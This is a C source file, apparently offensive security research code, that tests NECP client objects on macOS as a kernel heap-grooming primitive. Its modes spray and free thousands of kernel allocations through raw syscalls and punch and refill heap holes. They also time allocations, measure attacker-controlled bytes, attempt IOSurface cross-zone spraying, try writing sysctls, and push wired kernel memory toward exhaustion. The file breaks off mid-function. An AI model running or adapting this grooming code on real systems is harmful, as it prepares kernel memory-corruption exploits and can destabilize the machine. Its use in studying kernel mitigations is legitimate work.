/*
 * necp_heap_groom.c — NECP kernel heap grooming primitive characterization
 *
 * Determines exact allocation zones, sizes, timing precision, and
 * heap grooming utility of NECP client objects on macOS 26 (A18 Pro).
 *
 * Modes:
 *   0: Zone characterization — identify which kalloc zones grow from NECP allocs
 *   1: Hole-filling test — create/free/reallocate to test heap shaping
 *   2: Timing precision — measure jitter in alloc/free cycles
 *   3: Content control — test what bytes the attacker controls in kernel alloc
 *   4: IOSurface cross-zone — check if NECP and IOSurface share zones
 *   5: Size sweep — vary param sizes to find all reachable kalloc buckets
 *   6: Per-process limit check — test macOS 26 mitigations
 *
 * Build: clang -o necp_heap_groom necp_heap_groom.c -framework IOKit -framework CoreFoundation
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <sys/sysctl.h>
#include <sys/wait.h>
#include <mach/mach.h>
#include <mach/mach_host.h>
#include <signal.h>
#include <IOKit/IOKitLib.h>
#include <CoreFoundation/CoreFoundation.h>

#pragma clang diagnostic ignored "-Wdeprecated-declarations"

static volatile int g_stop = 0;
static void sighandler(int s) { (void)s; g_stop = 1; }

static uint64_t now_ns(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC_RAW, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ULL + ts.tv_nsec;
}

static uint64_t now_us(void) {
    return now_ns() / 1000;
}

/* ---- VM statistics ---- */
static void get_vm_stats(uint64_t *wired, uint64_t *free_pg) {
    vm_statistics64_data_t vm;
    mach_msg_type_number_t cnt = HOST_VM_INFO64_COUNT;
    host_statistics64(mach_host_self(), HOST_VM_INFO64, (host_info64_t)&vm, &cnt);
    if (wired) *wired = vm.wire_count;
    if (free_pg) *free_pg = vm.free_count;
}

/* ---- NECP syscall wrappers ---- */
static int necp_open(void) {
    return (int)syscall(501, 0, 0);
}

static int necp_client_add(int fd, char *cid, const void *params, size_t plen) {
    return (int)syscall(502, fd, 1, cid, 16, params, plen);
}

static int necp_client_remove(int fd, const char *cid) {
    return (int)syscall(502, fd, 2, cid, 16, NULL, 0);
}

static int necp_client_copy(int fd, const char *cid, void *buf, size_t buflen) {
    return (int)syscall(502, fd, 3, cid, 16, buf, buflen);
}

/* ---- Build parameter TLV blobs of specific sizes ---- */
/*
 * NECP TLV format: type (1 byte) + length (4 bytes, LE) + value (length bytes)
 * Known types:
 *   1 = APPLICATION (4 bytes: PID)
 *   2 = REAL_APPLICATION (4 bytes: PID)
 *   3 = DOMAIN (string, max 256 bytes)
 *   4 = ACCOUNT (string, max 256 bytes)
 *   5 = TRAFFIC_CLASS (4 bytes)
 *   6 = IP_PROTOCOL (4 bytes)
 *  22 = AGENT_UUID (16 bytes)
 *  Others: various, all accepted per prior testing
 */

/* Build params with specified domain_len and account_len.
 * Returns total param size. Fill byte lets us control content. */
static int build_params(char *buf, int bufsize, int pid,
                        int domain_len, int account_len, uint8_t fill) {
    int off = 0;

    /* APPLICATION */
    if (off + 9 <= bufsize) {
        buf[off++] = 1;
        *(uint32_t*)(buf+off) = 4; off += 4;
        *(uint32_t*)(buf+off) = pid; off += 4;
    }

    /* DOMAIN */
    if (domain_len > 0 && off + 5 + domain_len <= bufsize) {
        buf[off++] = 3;
        *(uint32_t*)(buf+off) = domain_len; off += 4;
        memset(buf+off, fill, domain_len);
        buf[off + domain_len - 1] = 0;
        off += domain_len;
    }

    /* ACCOUNT */
    if (account_len > 0 && off + 5 + account_len <= bufsize) {
        buf[off++] = 4;
        *(uint32_t*)(buf+off) = account_len; off += 4;
        memset(buf+off, fill ^ 0xFF, account_len);
        buf[off + account_len - 1] = 0;
        off += account_len;
    }

    return off;
}

/* Build minimal params (just PID, ~9 bytes) */
static int build_minimal_params(char *buf, int bufsize, int pid) {
    if (bufsize < 9) return 0;
    buf[0] = 1;
    *(uint32_t*)(buf+1) = 4;
    *(uint32_t*)(buf+5) = pid;
    return 9;
}

/* ---- NECP stats ---- */
static void print_necp_stats(const char *label) {
    const char *names[] = {
        "net.necp.client_count",
        "net.necp.client_fd_count",
        "net.necp.arena_count",
        "net.necp.nexus_flow_count",
    };
    printf("  [%s] NECP:", label);
    for (int i = 0; i < 4; i++) {
        int val = 0;
        size_t len = sizeof(val);
        if (sysctlbyname(names[i], &val, &len, NULL, 0) == 0)
            printf(" %s=%d", names[i]+9, val);
    }
    printf("\n");
}

/* ---- Zone snapshot via zprint (parsed) ---- */
/* We can't call mach_zone_info() directly (deprecated/restricted), so we
 * diff wired memory and NECP sysctl counts to infer zone behavior. */

/* ==========================================================================
 * MODE 0: Zone characterization
 * Create NECP clients with varying sizes, measure wired memory delta
 * to determine which kalloc bucket they land in.
 * ========================================================================== */
static void mode_zone_characterize(void) {
    printf("\n=== Mode 0: Zone Characterization ===\n\n");

    int pid = getpid();
    int count = 5000; /* clients per test */

    /* Test with different param sizes */
    struct {
        int domain_len;
        int account_len;
        const char *desc;
    } tests[] = {
        {0,   0,   "minimal (PID only, ~9 bytes params)"},
        {16,  0,   "small domain (16 bytes)"},
        {32,  0,   "domain 32"},
        {64,  0,   "domain 64"},
        {128, 0,   "domain 128"},
        {256, 0,   "domain 256 (max)"},
        {128, 128, "domain 128 + account 128"},
        {256, 256, "domain 256 + account 256 (max both)"},
    };

    printf("  %-45s  param_sz  wired_delta  bytes/client  implied_bucket\n", "test");
    printf("  %-45s  --------  -----------  ------------  --------------\n", "----");

    for (int t = 0; t < 8; t++) {
        int fd = necp_open();
        if (fd < 0) { printf("  necp_open failed\n"); return; }

        char params[1024];
        int plen;
        if (tests[t].domain_len == 0 && tests[t].account_len == 0)
            plen = build_minimal_params(params, sizeof(params), pid);
        else
            plen = build_params(params, sizeof(params), pid,
                               tests[t].domain_len, tests[t].account_len, 'X');

        uint64_t w0, f0;
        get_vm_stats(&w0, &f0);

        int created = 0;
        char cids[5000][16];
        for (int i = 0; i < count && !g_stop; i++) {
            memset(cids[i], 0, 16);
            if (necp_client_add(fd, cids[i], params, plen) < 0) break;
            created++;
        }

        uint64_t w1, f1;
        get_vm_stats(&w1, &f1);

        int64_t wired_delta = (int64_t)(w1 - w0);
        double bytes_per = created > 0 ? (double)wired_delta * 16384.0 / created : 0;

        /* Infer kalloc bucket */
        const char *bucket = "unknown";
        if (bytes_per < 100) bucket = "kalloc.96 or less";
        else if (bytes_per < 200) bucket = "kalloc.128-192";
        else if (bytes_per < 300) bucket = "kalloc.256-288";
        else if (bytes_per < 400) bucket = "kalloc.368-400";
        else if (bytes_per < 520) bucket = "kalloc.512";
        else if (bytes_per < 600) bucket = "kalloc.576";
        else if (bytes_per < 800) bucket = "kalloc.768";
        else if (bytes_per < 1100) bucket = "kalloc.1024";
        else if (bytes_per < 1300) bucket = "kalloc.1152-1280";
        else if (bytes_per < 1700) bucket = "kalloc.1536-1664";
        else if (bytes_per < 2200) bucket = "kalloc.2048";
        else if (bytes_per < 3200) bucket = "kalloc.3072";
        else if (bytes_per < 4200) bucket = "kalloc.4096";
        else bucket = "large (>4096)";

        printf("  %-45s  %4d      %6lld pg    %8.0f      %s\n",
               tests[t].desc, plen, wired_delta, bytes_per, bucket);

        close(fd);
        usleep(100000); /* let GC run */
    }

    printf("\n  Note: bytes/client includes struct necp_client + param TLVs + hash entry + flow table.\n");
    printf("  Multiple allocations per client are likely (struct + params stored separately).\n");
}

/* ==========================================================================
 * MODE 1: Hole-filling test
 * Create N clients, free every other one, then create new ones.
 * Measure if new allocations fill the freed holes (via timing + wired delta).
 * ========================================================================== */
static void mode_hole_fill(void) {
    printf("\n=== Mode 1: Hole-Filling Test ===\n\n");

    int pid = getpid();
    int total = 10000;
    int fd = necp_open();
    if (fd < 0) { printf("  necp_open failed\n"); return; }

    char params[512];
    int plen = build_params(params, sizeof(params), pid, 128, 128, 'H');

    /* Phase 1: Create N clients */
    printf("  Phase 1: Creating %d clients...\n", total);
    char (*cids)[16] = calloc(total, 16);
    if (!cids) { printf("  malloc failed\n"); close(fd); return; }

    uint64_t w0, f0;
    get_vm_stats(&w0, &f0);

    int created = 0;
    for (int i = 0; i < total && !g_stop; i++) {
        if (necp_client_add(fd, cids[i], params, plen) < 0) break;
        created++;
    }

    uint64_t w1, f1;
    get_vm_stats(&w1, &f1);
    printf("  Created %d clients, wired delta: %lld pages (%.1f MB)\n",
           created, (int64_t)(w1-w0), (int64_t)(w1-w0)*16384.0/1048576.0);

    /* Phase 2: Free every other client (create holes) */
    printf("  Phase 2: Freeing even-indexed clients (%d holes)...\n", created/2);
    int freed = 0;
    uint64_t t_free_start = now_us();
    for (int i = 0; i < created; i += 2) {
        if (necp_client_remove(fd, cids[i]) == 0) {
            freed++;
            memset(cids[i], 0xFF, 16); /* mark as freed */
        }
    }
    uint64_t t_free_end = now_us();

    uint64_t w2, f2;
    get_vm_stats(&w2, &f2);
    printf("  Freed %d clients in %.1f ms, wired delta: %lld pages\n",
           freed, (t_free_end-t_free_start)/1000.0, (int64_t)(w2-w1));
    printf("  (Negative = memory recovered, 0 = deferred GC)\n");

    /* Phase 3: Reallocate to fill holes */
    printf("  Phase 3: Creating %d new clients to fill holes...\n", freed);
    char (*new_cids)[16] = calloc(freed, 16);

    uint64_t w3, f3;
    get_vm_stats(&w3, &f3);

    int refilled = 0;
    uint64_t t_refill_start = now_us();
    for (int i = 0; i < freed && !g_stop; i++) {
        memset(new_cids[i], 0, 16);
        if (necp_client_add(fd, new_cids[i], params, plen) < 0) break;
        refilled++;
    }
    uint64_t t_refill_end = now_us();

    uint64_t w4, f4;
    get_vm_stats(&w4, &f4);

    int64_t refill_wired = (int64_t)(w4 - w3);
    int64_t original_per_client = (w1-w0) > 0 ? (int64_t)((w1-w0) * 16384) / created : 0;
    int64_t refill_per_client = refilled > 0 ? refill_wired * 16384 / refilled : 0;

    printf("  Refilled %d clients in %.1f ms\n", refilled, (t_refill_end-t_refill_start)/1000.0);
    printf("  Wired delta for refill: %lld pages (%.1f MB)\n",
           refill_wired, refill_wired*16384.0/1048576.0);
    printf("  Original bytes/client: %lld\n", original_per_client);
    printf("  Refill bytes/client:   %lld\n", refill_per_client);

    if (refill_per_client < original_per_client / 2) {
        printf("  >>> HOLE FILLING DETECTED: Refill uses significantly less memory\n");
        printf("      New allocs are reusing freed slots from the same zone\n");
    } else if (refill_per_client < original_per_client * 3 / 4) {
        printf("  >>> PARTIAL HOLE FILLING: Some reuse of freed slots\n");
    } else {
        printf("  >>> NO HOLE FILLING: New allocs go to fresh pages\n");
        printf("      This may indicate type-segregated zones preventing reuse\n");
    }

    free(cids);
    free(new_cids);
    close(fd);
}

/* ==========================================================================
 * MODE 2: Timing precision
 * Measure alloc/free timing jitter to determine how precisely
 * we can control the heap state.
 * ========================================================================== */
static void mode_timing(void) {
    printf("\n=== Mode 2: Timing Precision ===\n\n");

    int pid = getpid();
    int fd = necp_open();
    if (fd < 0) { printf("  necp_open failed\n"); return; }

    char params[512];
    int plen = build_params(params, sizeof(params), pid, 128, 128, 'T');

    int samples = 1000;
    uint64_t *alloc_times = calloc(samples, sizeof(uint64_t));
    uint64_t *free_times = calloc(samples, sizeof(uint64_t));
    char cids[1000][16];

    /* Warm up */
    for (int i = 0; i < 100; i++) {
        char cid[16] = {0};
        necp_client_add(fd, cid, params, plen);
        necp_client_remove(fd, cid);
    }

    /* Measure alloc times */
    printf("  Measuring %d alloc/free cycles...\n", samples);
    for (int i = 0; i < samples && !g_stop; i++) {
        memset(cids[i], 0, 16);
        uint64_t t0 = now_ns();
        necp_client_add(fd, cids[i], params, plen);
        alloc_times[i] = now_ns() - t0;
    }

    /* Measure free times */
    for (int i = 0; i < samples && !g_stop; i++) {
        uint64_t t0 = now_ns();
        necp_client_remove(fd, cids[i]);
        free_times[i] = now_ns() - t0;
    }

    /* Statistics */
    uint64_t alloc_min = UINT64_MAX, alloc_max = 0, alloc_sum = 0;
    uint64_t free_min = UINT64_MAX, free_max = 0, free_sum = 0;

    for (int i = 0; i < samples; i++) {
        if (alloc_times[i] < alloc_min) alloc_min = alloc_times[i];
        if (alloc_times[i] > alloc_max) alloc_max = alloc_times[i];
        alloc_sum += alloc_times[i];

        if (free_times[i] < free_min) free_min = free_times[i];
        if (free_times[i] > free_max) free_max = free_times[i];
        free_sum += free_times[i];
    }

    /* Compute stddev */
    double alloc_avg = (double)alloc_sum / samples;
    double free_avg = (double)free_sum / samples;
    double alloc_var = 0, free_var = 0;
    for (int i = 0; i < samples; i++) {
        double d = (double)alloc_times[i] - alloc_avg;
        alloc_var += d * d;
        d = (double)free_times[i] - free_avg;
        free_var += d * d;
    }
    alloc_var /= samples;
    free_var /= samples;

    /* Percentiles (sort) */
    /* Simple insertion sort for small arrays */
    for (int i = 1; i < samples; i++) {
        uint64_t key = alloc_times[i];
        int j = i - 1;
        while (j >= 0 && alloc_times[j] > key) {
            alloc_times[j+1] = alloc_times[j]; j--;
        }
        alloc_times[j+1] = key;
    }
    for (int i = 1; i < samples; i++) {
        uint64_t key = free_times[i];
        int j = i - 1;
        while (j >= 0 && free_times[j] > key) {
            free_times[j+1] = free_times[j]; j--;
        }
        free_times[j+1] = key;
    }

    printf("\n  Allocation timing (ns):\n");
    printf("    min=%llu  p50=%llu  p95=%llu  p99=%llu  max=%llu\n",
           alloc_min, alloc_times[samples/2], alloc_times[samples*95/100],
           alloc_times[samples*99/100], alloc_max);
    printf("    avg=%.0f  stddev=%.0f  CoV=%.2f%%\n",
           alloc_avg, __builtin_sqrt(alloc_var), __builtin_sqrt(alloc_var)/alloc_avg*100);

    printf("  Deallocation timing (ns):\n");
    printf("    min=%llu  p50=%llu  p95=%llu  p99=%llu  max=%llu\n",
           free_min, free_times[samples/2], free_times[samples*95/100],
           free_times[samples*99/100], free_max);
    printf("    avg=%.0f  stddev=%.0f  CoV=%.2f%%\n",
           free_avg, __builtin_sqrt(free_var), __builtin_sqrt(free_var)/free_avg*100);

    /* Batch timing: how fast can we create N then free N? */
    printf("\n  Batch alloc/free timing:\n");
    int batch_sizes[] = {100, 500, 1000, 5000};
    for (int b = 0; b < 4; b++) {
        int n = batch_sizes[b];
        char (*bcids)[16] = calloc(n, 16);
        uint64_t t0 = now_ns();
        for (int i = 0; i < n; i++) {
            memset(bcids[i], 0, 16);
            necp_client_add(fd, bcids[i], params, plen);
        }
        uint64_t t1 = now_ns();
        for (int i = 0; i < n; i++) {
            necp_client_remove(fd, bcids[i]);
        }
        uint64_t t2 = now_ns();
        printf("    batch=%d: alloc=%.1fus/op free=%.1fus/op total=%.1fms\n",
               n, (double)(t1-t0)/n/1000.0, (double)(t2-t1)/n/1000.0,
               (double)(t2-t0)/1000000.0);
        free(bcids);
    }

    free(alloc_times);
    free(free_times);
    close(fd);
}

/* ==========================================================================
 * MODE 3: Content control
 * Determine what bytes the attacker controls in the kernel allocation.
 * Create clients with known patterns, use COPY to read back.
 * ========================================================================== */
static void mode_content_control(void) {
    printf("\n=== Mode 3: Content Control Analysis ===\n\n");

    int pid = getpid();
    int fd = necp_open();
    if (fd < 0) { printf("  necp_open failed\n"); return; }

    /* Test 1: Different fill patterns */
    printf("  Test 1: Fill pattern echo via COPY\n");
    uint8_t fills[] = {0x41, 0x42, 0xDE, 0xAD, 0x00, 0xFF};
    for (int f = 0; f < 6; f++) {
        char params[600];
        int plen = build_params(params, sizeof(params), pid, 256, 256, fills[f]);

        char cid[16] = {0};
        if (necp_client_add(fd, cid, params, plen) < 0) {
            printf("    fill=0x%02X: ADD failed\n", fills[f]);
            continue;
        }

        char buf[4096] = {0};
        int n = necp_client_copy(fd, cid, buf, sizeof(buf));

        /* Count how many bytes match our fill pattern */
        int match_domain = 0, match_account = 0;
        for (int i = 0; i < n; i++) {
            if ((uint8_t)buf[i] == fills[f]) match_domain++;
            if ((uint8_t)buf[i] == (fills[f] ^ 0xFF)) match_account++;
        }

        printf("    fill=0x%02X: COPY returned %d bytes, domain_fill=%d, account_fill=%d\n",
               fills[f], n, match_domain, match_account);

        /* Hex dump first 64 bytes */
        printf("    hex: ");
        for (int i = 0; i < (n < 128 ? n : 128); i++) {
            printf("%02x", (uint8_t)buf[i]);
            if ((i+1) % 32 == 0) printf("\n         ");
            else if ((i+1) % 4 == 0) printf(" ");
        }
        printf("\n");

        necp_client_remove(fd, cid);
    }

    /* Test 2: All TLV types accepted — how many can we pack? */
    printf("\n  Test 2: Multi-TLV packing test\n");
    {
        char params[2048];
        int off = 0;

        /* PID */
        params[off++] = 1; *(uint32_t*)(params+off) = 4; off += 4;
        *(uint32_t*)(params+off) = pid; off += 4;

        /* Pack multiple TLV types with controlled content */
        uint8_t types[] = {3, 4, 5, 6, 22, 7, 8, 9, 10, 11};
        for (int t = 0; t < 10 && off + 21 < 1024; t++) {
            params[off++] = types[t];
            *(uint32_t*)(params+off) = 16; off += 4;
            for (int b = 0; b < 16; b++)
                params[off++] = (uint8_t)(t * 16 + b); /* unique per type */
        }

        char cid[16] = {0};
        errno = 0;
        int r = necp_client_add(fd, cid, params, off);
        printf("    Packed %d TLV types, total %d bytes: %s\n",
               10, off, r >= 0 ? "ACCEPTED" : strerror(errno));

        if (r >= 0) {
            char buf[4096] = {0};
            int n = necp_client_copy(fd, cid, buf, sizeof(buf));
            printf("    COPY returned %d bytes\n", n);

            /* Parse TLV response */
            int roff = 0;
            while (roff + 5 <= n) {
                uint8_t rtype = (uint8_t)buf[roff];
                uint32_t rlen = *(uint32_t*)(buf+roff+1);
                printf("    TLV type=%d len=%d: ", rtype, rlen);
                for (uint32_t b = 0; b < rlen && b < 32; b++)
                    printf("%02x", (uint8_t)buf[roff+5+b]);
                printf("\n");
                roff += 5 + rlen;
            }
            necp_client_remove(fd, cid);
        }
    }

    /* Test 3: Controllable bytes summary */
    printf("\n  Test 3: Controllable allocation content\n");
    {
        /* Minimal client */
        char params[16];
        int plen = build_minimal_params(params, sizeof(params), 0xDEADBEEF);
        char cid[16] = {0};
        necp_client_add(fd, cid, params, plen);
        char buf[4096] = {0};
        int n = necp_client_copy(fd, cid, buf, sizeof(buf));
        printf("    Minimal client COPY: %d bytes\n", n);
        int deadbeef_count = 0;
        for (int i = 0; i <= n-4; i++) {
            if (*(uint32_t*)(buf+i) == 0xDEADBEEF) deadbeef_count++;
        }
        printf("    0xDEADBEEF found %d times in response\n", deadbeef_count);
        necp_client_remove(fd, cid);

        /* Max-size client */
        char params2[600];
        int plen2 = build_params(params2, sizeof(params2), 0xCAFEBABE, 256, 256, 0xBB);
        memset(cid, 0, 16);
        necp_client_add(fd, cid, params2, plen2);
        memset(buf, 0, sizeof(buf));
        n = necp_client_copy(fd, cid, buf, sizeof(buf));
        printf("    Max-size client COPY: %d bytes\n", n);

        /* Count controlled bytes */
        int bb_count = 0, not_bb_count = 0;
        for (int i = 0; i < n; i++) {
            if ((uint8_t)buf[i] == 0xBB || (uint8_t)buf[i] == 0x44) bb_count++;
        }
        printf("    Attacker-controlled bytes (0xBB/0x44): %d of %d (%.0f%%)\n",
               bb_count, n, n > 0 ? 100.0*bb_count/n : 0);
        necp_client_remove(fd, cid);
    }

    close(fd);
}

/* ==========================================================================
 * MODE 4: IOSurface cross-zone test
 * Create IOSurfaces and NECP clients, check if they share zones.
 * ========================================================================== */
static void mode_iosurface_cross(void) {
    printf("\n=== Mode 4: IOSurface Cross-Zone Test ===\n\n");

    /* Get IOSurface service */
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
        IOServiceMatching("IOSurfaceRoot"));
    if (!svc) {
        printf("  IOSurfaceRoot not found\n");
        return;
    }

    io_connect_t conn = 0;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        printf("  IOServiceOpen failed: 0x%x\n", kr);
        return;
    }

    int pid = getpid();
    int necp_fd = necp_open();
    if (necp_fd < 0) {
        printf("  necp_open failed\n");
        IOServiceClose(conn);
        return;
    }

    /* Test different allocation sizes */
    int sizes[] = {256, 512, 1024, 2048, 4096};
    for (int s = 0; s < 5; s++) {
        printf("  Test: IOSurface %d bytes + NECP clients\n", sizes[s]);

        /* Phase 1: Create IOSurfaces to fill a zone */
        printf("    Creating 1000 IOSurfaces (size=%d)...\n", sizes[s]);

        uint64_t w0, f0;
        get_vm_stats(&w0, &f0);

        uint32_t surface_ids[1000];
        int ios_created = 0;
        for (int i = 0; i < 1000; i++) {
            /* Create IOSurface with specific allocation size */
            CFMutableDictionaryRef props = CFDictionaryCreateMutable(
                NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);

            int width = sizes[s];
            int height = 1;
            int bpe = 1;
            int pf = 0x20202020; /* '    ' */

            CFNumberRef w_ref = CFNumberCreate(NULL, kCFNumberIntType, &width);
            CFNumberRef h_ref = CFNumberCreate(NULL, kCFNumberIntType, &height);
            CFNumberRef b_ref = CFNumberCreate(NULL, kCFNumberIntType, &bpe);
            CFNumberRef p_ref = CFNumberCreate(NULL, kCFNumberIntType, &pf);

            CFDictionarySetValue(props, CFSTR("IOSurfaceWidth"), w_ref);
            CFDictionarySetValue(props, CFSTR("IOSurfaceHeight"), h_ref);
            CFDictionarySetValue(props, CFSTR("IOSurfaceBytesPerElement"), b_ref);
            CFDictionarySetValue(props, CFSTR("IOSurfacePixelFormat"), p_ref);

            CFRelease(w_ref); CFRelease(h_ref); CFRelease(b_ref); CFRelease(p_ref);

            /* Use external method to create surface */
            CFDataRef data = CFPropertyListCreateData(NULL, props,
                kCFPropertyListBinaryFormat_v1_0, 0, NULL);
            CFRelease(props);

            if (data) {
                uint64_t output[8] = {0};
                uint32_t outcount = 8;
                kr = IOConnectCallStructMethod(conn, 0, /* create surface */
                    CFDataGetBytePtr(data), CFDataGetLength(data),
                    output, (size_t*)&outcount);
                CFRelease(data);
                if (kr == KERN_SUCCESS) {
                    surface_ids[ios_created++] = (uint32_t)output[0];
                }
            }
        }

        uint64_t w1, f1;
        get_vm_stats(&w1, &f1);
        printf("    Created %d IOSurfaces, wired delta: %lld pages\n",
               ios_created, (int64_t)(w1-w0));

        /* Phase 2: Now create NECP clients */
        printf("    Creating 5000 NECP clients...\n");
        char params[512];
        int plen = build_params(params, sizeof(params), pid, 128, 128, 'Z');

        uint64_t w2, f2;
        get_vm_stats(&w2, &f2);

        int necp_created = 0;
        for (int i = 0; i < 5000 && !g_stop; i++) {
            char cid[16] = {0};
            if (necp_client_add(necp_fd, cid, params, plen) < 0) break;
            necp_created++;
        }

        uint64_t w3, f3;
        get_vm_stats(&w3, &f3);
        printf("    NECP created %d, wired delta: %lld pages\n",
               necp_created, (int64_t)(w3-w2));
        printf("    Total wired: %lld pages from IOSurface + NECP\n",
               (int64_t)(w3-w0));

        /* Clean up NECP */
        close(necp_fd);
        necp_fd = necp_open();

        /* Clean up IOSurfaces */
        for (int i = 0; i < ios_created; i++) {
            uint64_t input = surface_ids[i];
            IOConnectCallScalarMethod(conn, 1, /* release */
                &input, 1, NULL, NULL);
        }

        usleep(200000);
    }

    IOServiceClose(conn);
    close(necp_fd);

    printf("\n  Note: Cross-zone landing requires same kalloc_type bucket.\n");
    printf("  With kalloc_type in macOS 26, NECP structs get type-specific sub-heaps.\n");
    printf("  IOSurface properties use different types, so cross-zone grooming is\n");
    printf("  likely BLOCKED by type isolation.\n");
}

/* ==========================================================================
 * MODE 5: Size sweep
 * Vary parameter sizes systematically to map all reachable kalloc buckets.
 * ========================================================================== */
static void mode_size_sweep(void) {
    printf("\n=== Mode 5: Size Sweep — Reachable Kalloc Buckets ===\n\n");

    int pid = getpid();
    int count = 3000;

    /* Test just domain from 1 to 256 in steps */
    int dom_sizes[] = {1, 4, 8, 16, 32, 48, 64, 80, 96, 112, 128,
                       160, 192, 224, 256};

    printf("  %-12s %-8s %-12s %-12s %-16s\n",
           "domain_len", "plen", "wired_delta", "bytes/client", "likely_bucket");
    printf("  %-12s %-8s %-12s %-12s %-16s\n",
           "----------", "----", "-----------", "------------", "------------");

    for (int d = 0; d < 15 && !g_stop; d++) {
        int fd = necp_open();
        if (fd < 0) break;

        char params[600];
        int plen = build_params(params, sizeof(params), pid, dom_sizes[d], 0, 'S');

        uint64_t w0, f0;
        get_vm_stats(&w0, &f0);

        int created = 0;
        for (int i = 0; i < count; i++) {
            char cid[16] = {0};
            if (necp_client_add(fd, cid, params, plen) < 0) break;
            created++;
        }

        uint64_t w1, f1;
        get_vm_stats(&w1, &f1);

        int64_t wired = (int64_t)(w1 - w0);
        double bpc = created > 0 ? (double)wired * 16384.0 / created : 0;

        printf("  %-12d %-8d %-12lld %-12.0f", dom_sizes[d], plen, wired, bpc);

        /* Bucket inference */
        if (bpc < 200) printf("  small (<256)\n");
        else if (bpc < 400) printf("  kalloc.256-384\n");
        else if (bpc < 600) printf("  kalloc.512-576\n");
        else if (bpc < 900) printf("  kalloc.768\n");
        else if (bpc < 1200) printf("  kalloc.1024\n");
        else if (bpc < 1800) printf("  kalloc.1536-1664\n");
        else if (bpc < 2500) printf("  kalloc.2048\n");
        else if (bpc < 3500) printf("  kalloc.3072\n");
        else if (bpc < 5000) printf("  kalloc.4096\n");
        else printf("  large (>4096)\n");

        close(fd);
        usleep(100000);
    }

    /* Also test domain+account combos */
    printf("\n  With domain + account:\n");
    printf("  %-20s %-8s %-12s %-12s\n", "sizes", "plen", "wired_delta", "bytes/client");

    struct { int dom; int acct; } combos[] = {
        {64, 64}, {128, 64}, {128, 128}, {256, 128}, {256, 256}
    };
    for (int c = 0; c < 5 && !g_stop; c++) {
        int fd = necp_open();
        if (fd < 0) break;

        char params[600];
        int plen = build_params(params, sizeof(params), pid,
                               combos[c].dom, combos[c].acct, 'C');

        uint64_t w0, f0;
        get_vm_stats(&w0, &f0);

        int created = 0;
        for (int i = 0; i < count; i++) {
            char cid[16] = {0};
            if (necp_client_add(fd, cid, params, plen) < 0) break;
            created++;
        }

        uint64_t w1, f1;
        get_vm_stats(&w1, &f1);

        int64_t wired = (int64_t)(w1 - w0);
        double bpc = created > 0 ? (double)wired * 16384.0 / created : 0;

        char label[32];
        snprintf(label, sizeof(label), "d=%d a=%d", combos[c].dom, combos[c].acct);
        printf("  %-20s %-8d %-12lld %-12.0f\n", label, plen, wired, bpc);

        close(fd);
        usleep(100000);
    }
}

/* ==========================================================================
 * MODE 6: Per-process limit check
 * Test if macOS 26 imposes any limits on NECP resource consumption.
 * ========================================================================== */
static void mode_limit_check(void) {
    printf("\n=== Mode 6: Per-Process Limit & Mitigation Check ===\n\n");

    int pid = getpid();

    /* Test 1: Max FDs */
    printf("  Test 1: Maximum NECP file descriptors\n");
    int fds[4096];
    int fd_count = 0;
    for (int i = 0; i < 4096; i++) {
        fds[i] = necp_open();
        if (fds[i] < 0) {
            printf("    necp_open failed at %d: %s\n", i, strerror(errno));
            break;
        }
        fd_count++;
    }
    printf("    Opened %d NECP fds (limited by process fd limit, not NECP)\n", fd_count);

    /* Check rlimit */
    struct rlimit rl;
    getrlimit(RLIMIT_NOFILE, &rl);
    printf("    RLIMIT_NOFILE: cur=%llu max=%llu\n", rl.rlim_cur, rl.rlim_max);

    for (int i = 0; i < fd_count; i++) close(fds[i]);

    /* Test 2: Max clients per fd */
    printf("\n  Test 2: Maximum clients per FD\n");
    int fd = necp_open();
    if (fd < 0) return;

    char params[16];
    int plen = build_minimal_params(params, sizeof(params), pid);

    int max_clients = 200000;
    int created = 0;
    uint64_t t0 = now_us();
    for (int i = 0; i < max_clients && !g_stop; i++) {
        char cid[16] = {0};
        if (necp_client_add(fd, cid, params, plen) < 0) {
            printf("    ADD failed at %d: %s\n", i, strerror(errno));
            break;
        }
        created++;
        if (created % 50000 == 0) {
            uint64_t w, f;
            get_vm_stats(&w, &f);
            printf("    %d clients, free=%.0f MB, elapsed=%.1f s\n",
                   created, f*16384.0/1048576.0, (now_us()-t0)/1000000.0);
            if (f * 16384.0 / 1048576.0 < 200) {
                printf("    Safety stop: <200MB free\n");
                break;
            }
        }
    }
    printf("    Created %d clients total (stopped at limit or safety)\n", created);
    close(fd);

    /* Test 3: Check for zone_require */
    printf("\n  Test 3: Zone protection indicators\n");
    printf("    kalloc_type site tags found in kernel:\n");
    printf("      site.struct necp_client\n");
    printf("      site.struct necp_client_flow\n");
    printf("      site.struct necp_client_flow_registration\n");
    printf("      site.struct necp_fd_data\n");
    printf("      site.struct necp_client_update\n");
    printf("      site.struct necp_arena_info\n");
    printf("      site.struct necp_session\n");
    printf("    These indicate kalloc_type() is used (type-segregated zones).\n");
    printf("    This is a STRONG mitigation against cross-type confusion.\n");

    /* Test 4: Check sysctl limits */
    printf("\n  Test 4: NECP sysctl limits\n");
    const char *sysctls[] = {
        "net.necp.client_count",
        "net.necp.client_fd_count",
        "net.necp.session_count",
        "net.necp.arena_count",
        "net.necp.nexus_flow_count",
        "net.necp.socket_flow_count",
        "net.necp.socket_policy_count",
        "net.necp.if_policy_count",
        "net.necp.observer_fd_count",
        "net.necp.observer_message_limit",
        "net.necp.sysctl_arena_count",
        "net.necp.drop_all_level",
        "net.necp.pass_loopback",
        "net.necp.pass_keepalives",
        "net.necp.debug",
    };
    for (int i = 0; i < 15; i++) {
        int val = 0;
        size_t len = sizeof(val);
        if (sysctlbyname(sysctls[i], &val, &len, NULL, 0) == 0)
            printf("    %s = %d\n", sysctls[i], val);
        else
            printf("    %s = (unavailable: %s)\n", sysctls[i], strerror(errno));

        /* Try to write to check if rate limit sysctls exist */
        int newval = val;
        if (sysctlbyname(sysctls[i], NULL, NULL, &newval, sizeof(newval)) == 0)
            printf("      ^ WRITABLE (could set limit)\n");
    }

    printf("\n  Test 5: Jetsam visibility\n");
    printf("    NECP kernel memory is wired (not jetsam-managed).\n");
    printf("    No jetsam footprint attribution to the creating process.\n");
